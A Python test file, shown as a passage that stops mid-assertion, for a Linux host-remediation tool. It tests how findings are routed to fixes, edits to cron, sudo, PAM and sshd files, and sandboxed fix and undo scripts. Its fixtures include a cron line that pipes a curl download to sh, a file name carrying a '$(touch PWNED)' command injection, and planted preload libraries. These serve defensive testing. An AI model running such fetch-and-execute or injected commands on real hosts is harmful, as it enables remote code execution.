"""Host fixes on Linux (src/posture/remediation/host_fix.py and its helpers): from posture's own
findings to an approved plan that disables, quarantines or restores from the package, never
deletes, with an undo for every change.

Paths and names are random for every run. The fix and undo scripts run for real in a sandbox
folder, with stubs standing in for the tools only root may run (systemctl, usermod, setcap, apt-get,
visudo, sshd) and for `stat -c %u` on the quarantine folder."""

from __future__ import annotations

import base64
import hashlib
import os
import secrets
import shutil
import stat
import subprocess
from datetime import datetime, timezone
from pathlib import Path

import pytest
import yaml

from src.posture.remediation import apply, host_fix, linux_edits, linux_fixes, plans
from src.posture.remediation.host_fix_script import scripts
from src.posture.remediation.planner import Criteria
from src.posture.scanners import integrity, privilege, triage

NOW = datetime(2026, 11, 22, 16, tzinfo=timezone.utc)
PLAN = "plan-20261122T160000Z-0000abcd"


def _name(prefix: str = "") -> str:
    return prefix + secrets.token_hex(4)


def _finding(rule: str, path: str = "", title: str = "", host: str = "h1", *, name: str = "", version: str = "",
             severity: str = "high", scanner: str = "posture-integrity") -> dict:  # fmt: skip
    return {"rule": {"id": rule, "severity": severity}, "host": {"id": host},
            "package": {"path": path, "name": name, "version": version},
            "posture": {"fingerprint": secrets.token_hex(32), "untrusted": {"title": title},
                        "sources": [{"scanner": scanner}]}}  # fmt: skip


def _seen(path: Path, kind: str = "f", package: str = "-") -> dict:
    info = os.lstat(path)
    sha = hashlib.sha256(path.read_bytes()).hexdigest() if kind == "f" else "-"
    return {"kind": "T", "type": kind, "mode": f"{stat.S_IMODE(info.st_mode):o}", "uid": str(info.st_uid),
            "gid": str(info.st_gid), "inode": f"{info.st_dev}:{info.st_ino}", "sha256": sha,
            "packaged": "no" if package == "-" else "yes", "enabled": "-", "active": "-", "package": package,
            "parent": f"{os.lstat(path.parent).st_dev}:{os.lstat(path.parent).st_ino}", "shadows": "no"}  # fmt: skip


def _t_line(n: int, seen: dict) -> str:
    keys = ("type", "mode", "uid", "gid", "inode", "sha256", "packaged", "enabled", "active", "package", "parent",
            "shadows")  # fmt: skip
    return "\t".join(["T", str(n), *(seen[k] for k in keys)])


def _r_line(n: int, path: Path) -> str:
    info, content = os.lstat(path), path.read_bytes()
    return "\t".join(["R", str(n), base64.b64encode(str(path).encode()).decode(), hashlib.sha256(content).hexdigest(),
                      f"{info.st_dev}:{info.st_ino}", f"{stat.S_IMODE(info.st_mode):o}", str(info.st_uid),
                      str(info.st_gid), base64.b64encode(content).decode()])  # fmt: skip


class _Host:
    name, host_id, connect_target = "h1", "h1", "192.0.2.1"
    patch_user, onboard_user, connect_vars = "posture-patch", None, (("ansible_user", "posture-scan"),)
    login_keys: tuple[str, ...] | None = ()


# --- which finding gets which fix ---------------------------------------------------------------


class TestRouting:
    def _wanted(self, *findings, criteria=None) -> dict:
        found: dict = {}
        for finding in findings:
            host_fix._add(found, finding, criteria or Criteria(), {"h1": object()})
        return found.get("h1", {"actions": [], "manual": []})

    def test_each_kind_of_finding_gets_its_fix(self):
        suid, unit, trust = f"/usr/bin/{_name()}", f"/etc/systemd/system/{_name()}.service", f"/home/{_name()}/.rhosts"
        wanted = self._wanted(
            _finding("integrity.unexpected_suid", suid), _finding("persistence.unowned_autorun", unit),
            _finding("access.host_trust", trust), _finding("access.passwordless_login", "/etc/pam.d/rlogin"),
            _finding("integrity.modified_package_file", "/usr/lib/x86_64-linux-gnu/security/pam_unix.so"),
            _finding("persistence.unowned_autorun", "/usr/sbin/cron", "x, which differs from its package"),
            _finding("access.passwordless_login", "/etc/pam.d/rsh", "x: /etc/pam.d/rsh decides, which differs from its package"),
            _finding("hardening.world_writable_dir", "/srv/drop"),
            _finding("triage.account_no_password", name="toor", scanner="posture-triage-accounts"),
            _finding("triage.cron_temp_path", name="/etc/crontab", version="0123456789abcdef", scanner="posture-triage-cron"),
            _finding("triage.risky_capability", name="/usr/bin/python3.12", version="cap_setuid=ep"),
            _finding("triage.sshd_empty_passwords", name="sshd", version="yes", scanner="posture-triage-sshd"),
            _finding("triage.sudo_root_rule", name="ALL", version="/usr/bin/vi #48bb458e32cc"),
            _finding("triage.admin_primary_group", name="ops", version="sudo"),
            _finding("network.cleartext.ftp.21", scanner="nmap"),
        )  # fmt: skip
        assert [a["action"] for a in wanted["actions"]] == [
            "drop_setid", "quarantine", "quarantine", "edit_file", "restore_package_file", "restore_package_file",
            "restore_package_file", "add_sticky", "lock_account", "edit_file", "drop_caps", "edit_file", "edit_file",
            "primary_group_users", "disable_port_unit"]  # fmt: skip
        assert wanted["manual"] == []

    def test_an_extra_user_id_0_account_is_removed_only_when_its_finding_is_picked(self):
        finding = _finding(
            "triage.uid0_account", name="svcmaint", severity="critical", scanner="posture-triage-accounts"
        )
        unpicked = self._wanted(finding)
        assert unpicked["actions"] == []
        (manual,) = unpicked["manual"]
        assert "--finding" in manual["why"] and "exception" in manual["why"]
        fingerprint = finding["posture"]["fingerprint"]
        picked = self._wanted(finding, criteria=Criteria(fingerprints=(fingerprint[:12],)))
        assert [(a["action"], a["account"]) for a in picked["actions"]] == [("remove_uid0_account", "svcmaint")]

    def test_pam_modules_are_unloaded_then_moved_and_diversions_go_to_a_person(self):
        module = f"/usr/lib/x86_64-linux-gnu/security/{_name()}.so"
        wanted = self._wanted(
            _finding("persistence.unowned_autorun", module),
            _finding("persistence.unowned_autorun", f"/usr/bin/{_name()}", "pam entry /etc/pam.d/x (pam) ..."),
            _finding("persistence.unowned_autorun", f"/usr/sbin/{_name()}", "x, which a local dpkg diversion put"),
            _finding("integrity.unowned_program", module),  # opt-in: only when picked
        )
        assert [(a["action"], a.get("edit")) for a in wanted["actions"]] == [("edit_file", "pam"), ("edit_file", "pam")]
        assert [m["why"].split(":")[0] for m in wanted["manual"]] == ["a local dpkg diversion put it there"]

    def test_a_packaged_program_serving_a_port_has_its_processes_stopped(self):
        title = (
            "port 9001 is served by /usr/bin/python3.12 (cron.service): it runs /etc/x.py, which no package installed"
        )
        wanted = self._wanted(_finding("persistence.unowned_listener", "/usr/bin/python3.12:9001", title))
        assert [(a["action"], a["path"], a["port"]) for a in wanted["actions"]] == [
            ("stop_listener", "/usr/bin/python3.12", 9001)
        ]

    def test_only_posture_findings_that_need_a_fix_are_planned(self):
        """An imported batch never chooses what posture changes; inventory (info) needs no fix."""
        imported = _finding("integrity.unowned_suid", "/usr/bin/sudo", scanner="grype")
        stock = _finding("access.passwordless_login", "/etc/pam.d/login", severity="info")
        assert self._wanted(imported, stock) == {"actions": [], "manual": []}

    def test_a_title_never_chooses_the_target(self):
        """A crafted file name puts posture's own wording into a title: the target is the finding's path."""
        planted = f"/tmp/{_name()}"
        title = f"port 4444 is served by {planted} its program /usr/sbin/sshd, which no package installed"
        wanted = self._wanted(_finding("persistence.unowned_listener", f"{planted}:4444", title))
        assert [a["path"] for a in wanted["actions"]] == [planted]

    def test_unowned_programs_are_fixed_only_when_picked(self):
        finding = _finding("integrity.unowned_program", f"/usr/local/bin/{_name()}")
        assert self._wanted(finding)["actions"] == []
        picked = Criteria(fingerprints=(finding["posture"]["fingerprint"][:12],))
        assert [a["action"] for a in self._wanted(finding, criteria=picked)["actions"]] == ["quarantine"]

    def test_only_an_interpreter_serving_a_port_has_its_processes_stopped(self):
        unit = "port 22 is served by /usr/sbin/sshd (ssh.service): its unit ssh.service, which no package installed"
        action, why = linux_fixes.action(_finding("persistence.unowned_listener", "/usr/sbin/sshd:22", unit))
        assert action is None and "its unit's own finding fixes it" in why

    def test_odd_targets_go_to_a_person(self):
        for finding in (_finding("triage.uid0_account", name="a;b"), _finding("triage.root_ssh_key", name="root", version="x"),
                        _finding("integrity.unowned_suid", "/tmp/a\nb")):  # fmt: skip
            action, why = linux_fixes.action(finding)
            assert action is None and why


# --- the edits, proved with the scanners' own code ------------------------------------------------


class TestEdits:
    def test_a_cron_line_is_disabled_and_the_scan_no_longer_sees_it(self):
        line = "* * * * * root curl -s http://198.51.100.7/x | sh"
        content = f"SHELL=/bin/sh\n{line}\n0 1 * * * root /usr/bin/true\n".encode()
        digest = hashlib.sha256(line.encode()).hexdigest()[:16]
        assert triage.cron("h", [("/etc/crontab", "0", "644", content.decode().split("\n"))])
        new = linux_edits.cron(content, "/etc/crontab", digest, PLAN)
        assert new is not None and new.count(b"\n") == content.count(b"\n")
        assert new.split(b"\n")[1] == linux_edits.mark(PLAN) + line.encode()
        assert not triage.cron("h", [("/etc/crontab", "0", "644", new.decode().split("\n"))])
        assert linux_edits.cron(content, "/etc/crontab", "f" * 16, PLAN) is None

    def test_a_key_is_disabled_and_other_keys_stay(self):
        blob_a, blob_b = (base64.b64encode(os.urandom(51)).decode() for _ in range(2))
        content = f'ssh-ed25519 {blob_a} a\nfrom="192.0.2.1" ssh-ed25519 {blob_b} b\n'.encode()
        fingerprint = triage._fingerprint(blob_b)
        new = linux_edits.key(content, fingerprint, PLAN)
        assert new is not None and new.split(b"\n")[0] == content.split(b"\n")[0]
        assert new.split(b"\n")[1].startswith(linux_edits.mark(PLAN))

    def test_sshd_gets_the_safe_value_first_or_its_match_lines_disabled(self):
        content = b"Include /etc/ssh/sshd_config.d/*.conf\nPermitEmptyPasswords yes\nMatch User x\n  PermitEmptyPasswords yes\n"
        first = linux_edits.sshd(content, "PermitEmptyPasswords", "no", False, PLAN)
        assert first.split(b"\n")[1] == b"PermitEmptyPasswords no" and first.endswith(content)
        matched = linux_edits.sshd(content, "PermitEmptyPasswords", "no", True, PLAN).split(b"\n")
        assert matched[1] == b"PermitEmptyPasswords yes", "the global line is the first value's job, not this edit's"
        assert matched[3].startswith(linux_edits.mark(PLAN)) and matched[4] == b"  PermitEmptyPasswords no", (
            "set in the block"
        )

    def test_a_sudo_rule_is_found_through_aliases_and_continuations_and_only_its_lines_change(self):
        main = (b"Defaults env_reset\nUser_Alias OPS = alice, bob\nroot ALL=(ALL:ALL) ALL\n"
                b"OPS ALL=(root) NOPASSWD: \\\n    /usr/bin/vi\n%sudo ALL=(ALL:ALL) ALL\n")  # fmt: skip
        other = b"ALL ALL=(root) NOPASSWD: /usr/bin/dmesg\n"
        files = {"/etc/sudoers": main, "/etc/sudoers.d/x": other}
        reading = privilege.parse([(p, "0", "440", c.decode().split("\n")) for p, c in files.items()])
        rule = next(r for r in reading.rules if "bob" in r.principals)
        changed = linux_edits.sudo(files, "bob", linux_edits._digest(rule), PLAN)
        assert list(changed) == ["/etc/sudoers"]
        lines = changed["/etc/sudoers"].split(b"\n")
        assert lines[3].startswith(linux_edits.mark(PLAN)) and lines[4].startswith(linux_edits.mark(PLAN))
        assert lines[2] == b"root ALL=(ALL:ALL) ALL" and lines[5] == b"%sudo ALL=(ALL:ALL) ALL"
        every = next(r for r in reading.rules if "ALL" in r.principals)
        assert list(linux_edits.sudo(files, "ALL", linux_edits._digest(every), PLAN)) == ["/etc/sudoers.d/x"]
        assert linux_edits.sudo(files, "carol", "0" * 12, PLAN) is None

    def test_pam_lines_that_load_a_module_are_disabled_and_who_may_log_in_does_not_widen(self):
        module = "/usr/lib/x86_64-linux-gnu/security/pam_planted.so"
        files = {
            "/etc/pam.d/common-auth": b"auth [success=1 default=ignore] pam_unix.so nullok\nauth requisite pam_deny.so\n"
            b"auth required pam_permit.so\nauth optional pam_planted.so\n",
            "/etc/pam.d/sshd": b"@include common-auth\n@include common-session\nsession optional pam_exec.so /usr/bin/zlog\n",
            "/etc/pam.d/common-session": b"session required pam_unix.so\n",
            "/etc/pam.d/login": b"auth sufficient /usr/lib/x86_64-linux-gnu/security/pam_planted.so\n@include common-auth\n",
        }
        changed = linux_edits.pam(files, module, PLAN)
        assert sorted(changed) == ["/etc/pam.d/common-auth", "/etc/pam.d/login"]
        assert changed["/etc/pam.d/common-auth"].split(b"\n")[3].startswith(linux_edits.mark(PLAN))
        assert changed["/etc/pam.d/login"].split(b"\n")[0].startswith(linux_edits.mark(PLAN))
        program = linux_edits.pam(files, "/usr/bin/zlog", PLAN)
        assert list(program) == ["/etc/pam.d/sshd"] and linux_edits.pam(files, "/usr/bin/other", PLAN) == {}

    def test_a_disabled_pam_line_leaves_every_jump_where_it_was(self):
        """A failed pam_unix skips one line (the gated one) and lands on the deny line. A bare comment
        would shift that jump past the deny line and let anyone in; the counted no-op that follows a
        disabled line keeps it landing there."""
        files = {
            "/etc/pam.d/su": b"auth [success=done default=1] pam_unix.so\nauth sufficient pam_gate.so\n"
            b"auth requisite pam_deny.so\nauth required pam_permit.so\n"
        }
        assert linux_edits._routes(files) == set()
        bare = {"/etc/pam.d/su": linux_edits._disable(linux_edits._lines(files["/etc/pam.d/su"]), {1}, PLAN)}
        assert linux_edits._routes(bare), "a bare comment shifts the jump"
        changed = linux_edits.pam(files, "/usr/lib/x86_64-linux-gnu/security/pam_gate.so", PLAN)
        assert changed["/etc/pam.d/su"].split(b"\n")[2] == b"auth [default=ignore] pam_permit.so"
        assert linux_edits._routes(changed) == set()

    def test_a_sudo_edit_never_takes_root_from_posture_s_own_patch_account(self):
        files = {"/etc/sudoers": b"alice, posture-patch ALL=(ALL) NOPASSWD: ALL\n",
                 "/etc/sudoers.d/x": b"%admins ALL=(ALL) NOPASSWD: ALL\n"}  # fmt: skip
        reading = privilege.parse([(p, "0", "440", c.decode().split("\n")) for p, c in files.items()])
        alice = next(r for r in reading.rules if "alice" in r.principals)
        assert linux_edits.sudo(files, "alice", linux_edits._digest(alice), PLAN, "posture-patch") is None
        own = {**files, "/etc/sudoers.d/crowdsentinel-patch": b"posture-patch ALL=(ALL) NOPASSWD: ALL\n"}
        assert list(linux_edits.sudo(own, "alice", linux_edits._digest(alice), PLAN, "posture-patch")) == [
            "/etc/sudoers"
        ]

    def test_reading_sudo_files_stays_linear_in_their_aliases(self):
        import time

        aliases = "".join(f"User_Alias A{i} = u{i}\n" for i in range(2000))
        rules = "".join(f"u{i} ALL=(root) /usr/bin/true{i}\n" for i in range(2000))
        files = {"/etc/sudoers": (aliases + rules + "bob ALL=(root) NOPASSWD: /usr/bin/vi\n").encode()}
        reading = privilege.parse([(p, "0", "440", c.decode().split("\n")) for p, c in files.items()])
        bob = next(r for r in reading.rules if "bob" in r.principals)
        started = time.monotonic()
        assert list(linux_edits.sudo(files, "bob", linux_edits._digest(bob), PLAN)) == ["/etc/sudoers"]
        assert time.monotonic() - started < 5

    def test_a_no_password_pam_file_loses_only_the_lines_that_let_someone_in(self):
        files = {"/etc/pam.d/rlogin": b"auth sufficient pam_permit.so\n@include common-auth\n",
                 "/etc/pam.d/common-auth": b"auth [success=1 default=ignore] pam_unix.so\nauth requisite pam_deny.so\n"
                                           b"auth required pam_permit.so\n"}  # fmt: skip
        changed = linux_edits.pam_route(files, "/etc/pam.d/rlogin", PLAN)
        assert list(changed) == ["/etc/pam.d/rlogin"]
        assert changed["/etc/pam.d/rlogin"].split(b"\n")[0].startswith(linux_edits.mark(PLAN))
        assert changed["/etc/pam.d/rlogin"].split(b"\n")[1:3] == [b"auth [default=ignore] pam_permit.so",
                                                               b"@include common-auth"]  # fmt: skip

    def test_apt_sources_lose_their_insecure_options_both_styles(self):
        one = b"deb [trusted=yes arch=amd64] http://198.51.100.9/repo stable main\ndeb http://deb.debian.org/debian bookworm main\n"
        new = linux_edits.apt(one, "/etc/apt/sources.list.d/x.list", PLAN)
        assert new.split(b"\n")[0] == b"deb [arch=amd64] http://198.51.100.9/repo stable main"
        assert not integrity._apt_findings("h", "x", new.decode())
        deb822 = b"Types: deb\nURIs: http://198.51.100.9/repo\nSuites: stable\nTrusted: yes\n"
        assert (
            linux_edits.apt(deb822, "/etc/apt/sources.list.d/x.sources", PLAN).split(b"\n")[3].startswith(b"# disabled")
        )
        assert linux_edits.apt(b"deb http://deb.debian.org/debian bookworm main\n", "x", PLAN) is None

    def test_a_dnf_repository_gets_its_check_back_on(self):
        repo = b"[main]\n[lab]\nbaseurl=http://198.51.100.9/\ngpgcheck=0\n[other]\nbaseurl=http://198.51.100.8/\n"
        new = linux_edits.dnf(repo, "/etc/yum.repos.d/lab.repo", "lab", "gpgcheck", False, PLAN)
        found = integrity._dnf_findings("h", "/etc/yum.repos.d/lab.repo", new.decode(), False)
        assert not [f for f in found if "[lab]" in f["package"]["path"]] and b"gpgcheck=1" in new


# --- the host check -------------------------------------------------------------------------------


def _check_script() -> str:
    play = yaml.safe_load(
        (Path(host_fix.__file__).parents[1] / "ansible/playbooks/remediate_hostfix_check.yml").read_text()
    )[0]
    (task,) = play["tasks"]
    assert play["pre_tasks"][1]["ansible.builtin.import_tasks"] == "patch_identity.yml"
    return task["vars"]["script"]


def test_the_check_only_reads_and_answers_by_line(tmp_path):
    target = tmp_path / "x"
    target.write_text("x")
    folder = tmp_path / "d"
    folder.mkdir()
    (folder / "a").write_text("rule a\n")
    (folder / "b").write_text("rule b\n")
    account = subprocess.run(["id", "-un"], capture_output=True, text=True).stdout.strip()
    requests = f"F\t{target}\nF\t{tmp_path}/gone\nR\t{target}\nD\t{folder}\nA\t{account}\nP\t{target}\n\n"
    ran = subprocess.run(["bash", "-c", _check_script(), "check"], input=requests, capture_output=True, text=True,
                         timeout=60, env={"PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    found = host_fix._answers(ran.stdout)
    assert found[1][0]["type"] == "f" and found[1][0]["sha256"] == hashlib.sha256(b"x").hexdigest()
    assert found[1][0]["packaged"] == "no" and found[2] == [{"kind": "M"}] and "Q\t6" in ran.stdout
    assert found[3][0]["content"] == b"x" and found[3][0]["path"] == str(target)
    assert sorted(r["path"].rsplit("/", 1)[1] for r in found[4]) == ["a", "b"]
    assert found[5][0]["uid"] == str(os.getuid()) and found[6][0]["caps"] == "-"


def test_the_check_names_the_program_serving_a_port():
    import socket
    import sys

    with socket.socket() as server:
        server.bind(("127.0.0.1", 0))
        server.listen()
        port = server.getsockname()[1]
        ran = subprocess.run(["bash", "-c", _check_script(), "check"], input=f"U\ttcp\t{port}\n", capture_output=True,
                             text=True, timeout=60, env={"PATH": "/usr/bin:/bin:/usr/sbin:/sbin", "LC_ALL": "C"})  # fmt: skip
    found = host_fix._answers(ran.stdout)
    if not shutil.which("ss"):
        pytest.skip("no ss here")
    assert [a["exe"] for a in found[1] if a["kind"] == "U"] == [os.path.realpath(sys.executable)]


def test_an_answer_whose_bytes_do_not_match_their_hash_is_dropped(tmp_path):
    target = tmp_path / "x"
    target.write_text("x")
    line = _r_line(1, target).split("\t")
    line[8] = base64.b64encode(b"y").decode()
    assert host_fix._answers("\t".join(line)) == {}


# --- the scripts, run for real in a sandbox -------------------------------------------------------


def _stubs(tmp_path: Path) -> Path:
    stubs = tmp_path / "stubs"
    stubs.mkdir(exist_ok=True)
    real_stat = subprocess.run(["sh", "-c", "command -v stat"], capture_output=True, text=True).stdout.strip()
    logged = ("systemctl", "usermod", "gpasswd", "setcap", "visudo", "sshd")
    for tool in logged:
        (stubs / tool).write_text(f'#!/bin/sh\necho "{tool} $*" >> "$LOG"\n')
    (stubs / "apt-get").write_text('#!/bin/sh\necho "apt-get $*" >> "$LOG"\nprintf restored > "$RESTORE"\n')
    (stubs / "stat").write_text(f'#!/bin/sh\n[ "$1 $2" = "-c %u" ] && {{ echo 0; exit 0; }}\nexec {real_stat} "$@"\n')
    (stubs / "install").write_text('#!/bin/sh\nfor a; do d=$a; done; mkdir -p -- "$d"\n')
    (stubs / "chown").write_text("#!/bin/sh\nexit 0\n")
    (stubs / "id").write_text('#!/bin/sh\n[ "$1" = -u ] && echo 1234; [ "$1" = -g ] && echo 27; exit 0\n')
    for stub in stubs.iterdir():
        stub.chmod(0o755)
    return stubs


def _run(script: str, tmp_path: Path, restore: Path | None = None, *, rooted: bool = False,
         preload: Path | None = None, **override: str) -> subprocess.CompletedProcess:  # fmt: skip
    """The script in the sandbox; `rooted`: its folders count as root's own (the sandbox is no root).
    `preload`: the file quarantine treats as /etc/ld.so.preload (so a test never touches the host's)."""
    stubs = _stubs(tmp_path)
    if rooted:
        script = script.replace("root_only() {", "root_only() { return 0; }\nroot_only_on_a_host() {", 1)
    for tool, body in override.items():
        (stubs / tool.replace("_", "-")).write_text(body)
        (stubs / tool.replace("_", "-")).chmod(0o755)  # a tool the sandbox did not have yet must run too
    env = {"PATH": f"{stubs}:/usr/bin:/bin", "LOG": str(tmp_path / "tools.log"), "HOME": str(tmp_path),
           "RESTORE": str(restore or tmp_path / "none"), "SETTLE": "0"}  # fmt: skip
    if preload is not None:
        env["PRELOAD"] = str(preload)
    script = script.replace("export PATH=/usr/sbin:/usr/bin:/sbin:/bin\n", "")
    return subprocess.run(["bash", "-c", script], capture_output=True, text=True, env=env, timeout=60)


def test_quarantining_a_preloaded_library_scrubs_ld_so_preload_and_undo_restores_it(tmp_path):
    # the bug: posture quarantined the malicious library but left /etc/ld.so.preload pointing at it,
    # so ld.so errored on every command and the next scan came back partial (nothing retired).
    work = tmp_path / "host"
    work.mkdir()
    lib = work / "libsysperf.so.1"
    lib.write_bytes(b"\x7fELF not-really")
    lib.chmod(0o755)
    preload = tmp_path / "ld.so.preload"
    preload.write_text(f"/usr/lib/keep-this.so\n{lib}\n")  # the loader preloads the planted lib
    steps = [_file_step("quarantine", lib, unit="-", running="-", enabled="-", active="-")]
    fix, undo = scripts("plan-x", "h1", steps, folder_root=str(tmp_path / "q"))

    ran = _run(fix, tmp_path, preload=preload)
    assert ran.returncode == 0, ran.stderr
    assert not lib.exists()  # the library is quarantined
    body = preload.read_text()
    assert str(lib) not in body and "/usr/lib/keep-this.so" in body  # its line gone, other lines kept

    back = _run(undo, tmp_path, preload=preload)
    assert back.returncode == 0, back.stderr
    assert lib.exists()  # put back
    assert str(lib) in preload.read_text()  # and the preload line restored


def test_quarantine_leaves_ld_so_preload_alone_when_it_does_not_reference_the_file(tmp_path):
    work = tmp_path / "host"
    work.mkdir()
    odd = work / "payload.bin"
    odd.write_text("x")
    odd.chmod(0o755)
    preload = tmp_path / "ld.so.preload"
    preload.write_text("/usr/lib/unrelated.so\n")
    steps = [_file_step("quarantine", odd, unit="-", running="-", enabled="-", active="-")]
    fix, _undo = scripts("plan-y", "h1", steps, folder_root=str(tmp_path / "q"))
    _run(fix, tmp_path, preload=preload)
    assert preload.read_text() == "/usr/lib/unrelated.so\n"  # untouched: it never referenced the file


def test_scrub_handles_a_single_line_preload(tmp_path):
    # the archetypal LD_PRELOAD layout: the preload file is ONE line, the planted library. grep -v
    # selects nothing (exit 1) here, so the write must not be gated on grep's status.
    work = tmp_path / "host"
    work.mkdir()
    lib = work / "libevil.so.1"
    lib.write_text("x")
    lib.chmod(0o755)
    preload = tmp_path / "ld.so.preload"
    preload.write_text(f"{lib}\n")  # the only line
    steps = [_file_step("quarantine", lib, unit="-", running="-", enabled="-", active="-")]
    fix, undo = scripts("plan-s", "h1", steps, folder_root=str(tmp_path / "q"))

    assert _run(fix, tmp_path, preload=preload).returncode == 0
    assert not lib.exists() and str(lib) not in preload.read_text()  # line gone (file now empty) — the HIGH case
    assert _run(undo, tmp_path, preload=preload).returncode == 0
    assert lib.exists() and preload.read_text().strip() == str(lib)  # the single line restored


def test_undo_adds_back_only_its_line_and_keeps_admin_edits(tmp_path):
    # undo must not blindly overwrite the whole preload file: an admin's later edit survives, and a
    # line for a still-quarantined library is never resurrected (per-line restore, not snapshot).
    work = tmp_path / "host"
    work.mkdir()
    lib = work / "liba.so.1"
    lib.write_text("x")
    lib.chmod(0o755)
    preload = tmp_path / "ld.so.preload"
    preload.write_text(f"{lib}\n")
    steps = [_file_step("quarantine", lib, unit="-", running="-", enabled="-", active="-")]
    fix, undo = scripts("plan-a", "h1", steps, folder_root=str(tmp_path / "q"))

    _run(fix, tmp_path, preload=preload)
    preload.write_text("/usr/lib/admin-added.so\n")  # an admin edits the file after the apply
    _run(undo, tmp_path, preload=preload)
    body = preload.read_text()
    assert "/usr/lib/admin-added.so" in body and str(lib) in body  # admin edit kept, our line re-added


def _file_step(op: str, path: Path, **extra) -> dict:
    seen = _seen(path)
    return {"op": op, "path": str(path), **{k: seen[k] for k in ("inode", "sha256", "mode", "uid", "gid")},
            "folder": seen["parent"], **extra}  # fmt: skip


class TestOnTheHost:
    def test_fixes_and_their_undo_change_exactly_what_the_plan_saw(self, tmp_path):
        work = tmp_path / "host"
        work.mkdir()
        suid, odd, unit, cron = (
            work / "tool",
            work / "a b'$(touch PWNED)",
            work / f"{_name()}.service",
            work / "crontab",
        )
        for path, body, mode in ((suid, "#!/bin/sh\n", 0o4755), (odd, "payload", 0o755), (unit, "[Unit]\n", 0o644),
                                 (cron, "* * * * * root /tmp/x\n", 0o644)):  # fmt: skip
            path.write_text(body)
            path.chmod(mode)
        new = b"# off\n"
        steps = [_file_step("chmod", suid, change="u-s,g-s"),
                 _file_step("quarantine", odd, unit="-", running="-", enabled="-", active="-"),
                 _file_step("quarantine", unit, unit="-", running="-", enabled="-", active="-"),
                 _file_step("edit", cron, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                            new_base64=base64.b64encode(new).decode())]  # fmt: skip
        fix, undo = scripts("plan-x", "h1", steps, folder_root=str(tmp_path / "q"))
        assert subprocess.run(["bash", "-n"], input=fix, text=True).returncode == 0
        ran = _run(fix, tmp_path)
        assert ran.returncode == 0 and "posture: host fixes done" in ran.stdout, ran.stdout + ran.stderr
        assert stat.S_IMODE(suid.stat().st_mode) == 0o755 and not odd.exists() and not (tmp_path / "PWNED").exists()
        assert cron.read_bytes() == new and stat.S_IMODE(cron.stat().st_mode) == 0o644
        kept = tmp_path / "q" / "plan-x" / "2"
        assert stat.S_IMODE(kept.stat().st_mode) == 0, "kept, never deleted, and no one may run it"
        kept.chmod(0o600)  # root reads it anyway; this sandbox is not root
        assert kept.read_bytes() == b"payload"
        ran = _run(undo, tmp_path, rooted=True)
        assert ran.returncode == 0, ran.stdout + ran.stderr
        assert stat.S_IMODE(suid.stat().st_mode) == 0o4755 and odd.read_text() == "payload"
        assert stat.S_IMODE(odd.stat().st_mode) == 0o755 and cron.read_text() == "* * * * * root /tmp/x\n"

    def test_the_undo_never_gives_rights_back_to_a_swapped_file_or_where_another_account_writes(self, tmp_path):
        work = tmp_path / "home"
        work.mkdir()
        tool, target = work / "x", tmp_path / "bash-like"
        tool.write_text("x")
        tool.chmod(0o4755)
        target.write_text("y")
        target.chmod(0o755)
        fix, undo = scripts(
            "plan-s", "h1", [_file_step("chmod", tool, change="u-s,g-s")], folder_root=str(tmp_path / "q")
        )
        assert _run(fix, tmp_path).returncode == 0 and stat.S_IMODE(tool.stat().st_mode) == 0o755
        tool.unlink()
        tool.symlink_to(target)  # the user swaps the fixed file for a link to another program
        ran = _run(undo, tmp_path, rooted=True)
        assert "is not what the fix left" in ran.stdout and stat.S_IMODE(target.stat().st_mode) == 0o755
        tool.unlink()
        tool.write_text("x")  # a new file in the user's folder (the old inode number may come back): never trusted
        ran = _run(undo, tmp_path)
        assert (
            "another account may write a folder above it" in ran.stdout and stat.S_IMODE(tool.stat().st_mode) != 0o4755
        )

    def test_the_undo_gives_set_id_back_only_under_root_s_own_folders(self, tmp_path):
        tool = tmp_path / "x"
        tool.write_text("x")
        tool.chmod(0o4755)
        fix, undo = scripts(
            "plan-r", "h1", [_file_step("chmod", tool, change="u-s,g-s")], folder_root=str(tmp_path / "q")
        )
        assert _run(fix, tmp_path).returncode == 0
        ran = _run(undo, tmp_path)  # the sandbox's folders are not root's own
        assert (
            "another account may write a folder above it" in ran.stdout and stat.S_IMODE(tool.stat().st_mode) == 0o755
        )

    def test_the_undo_skips_a_step_the_fix_never_did(self, tmp_path):
        crontab = tmp_path / "crontab"
        crontab.write_text("old\n")
        new = b"new\n"
        step = _file_step("edit", crontab, check="none", new_sha256=hashlib.sha256(new).hexdigest(),
                          new_base64=base64.b64encode(new).decode())  # fmt: skip
        crontab.write_text("changed by an admin\n")  # after the plan: the fix skips it
        fix, undo = scripts("plan-k", "h1", [step], folder_root=str(tmp_path / "q"))
        assert "skipped" in _run(fix, tmp_path).stdout
        assert "the fix did not change" in _run(undo, tmp_path, rooted=True).stdout
        assert crontab.read_text() == "changed by an admin\n"

    def test_a_file_changed_since_the_plan_is_left_alone(self, tmp_path):
        target = tmp_path / "tool"
        target.write_text("old")
        target.chmod(0o4755)
        step = _file_step("chmod", target, change="u-s,g-s")
        target.write_text("new")
        target.chmod(0o4755)  # a write by an ordinary account clears SUID itself
        fix, _ = scripts("plan-y", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path)
        assert "skipped" in ran.stdout and stat.S_IMODE(target.stat().st_mode) == 0o4755

    def test_an_edit_the_validator_refuses_changes_nothing(self, tmp_path):
        sudoers = tmp_path / "sudoers"
        sudoers.write_text("ALL ALL=(root) NOPASSWD: /usr/bin/vi\n")
        new = b"broken\n"
        step = _file_step("edit", sudoers, check="visudo", new_sha256=hashlib.sha256(new).hexdigest(),
                          new_base64=base64.b64encode(new).decode())  # fmt: skip
        fix, _ = scripts("plan-v", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path, visudo="#!/bin/sh\nexit 1\n")
        assert ran.returncode == 1 and "visudo refuses it" in ran.stdout
        assert sudoers.read_text() == "ALL ALL=(root) NOPASSWD: /usr/bin/vi\n"

    def test_a_package_file_is_put_back_by_the_package_manager_and_the_undo_restores_the_copy(self, tmp_path):
        target = tmp_path / "pam_unix.so"
        target.write_bytes(b"changed")
        step = _file_step("restore_pkg", target, manager="dpkg", package="libpam-modules:amd64")
        fix, undo = scripts("plan-p", "h1", [step], folder_root=str(tmp_path / "q"))
        ran = _run(fix, tmp_path, restore=target)
        assert ran.returncode == 0, ran.stdout + ran.stderr
        assert target.read_bytes() == b"restored"
        assert (
            "--reinstall" in (tmp_path / "tools.log").read_text()
            and "libpam-modules:amd64" in (tmp_path / "tools.log").read_text()
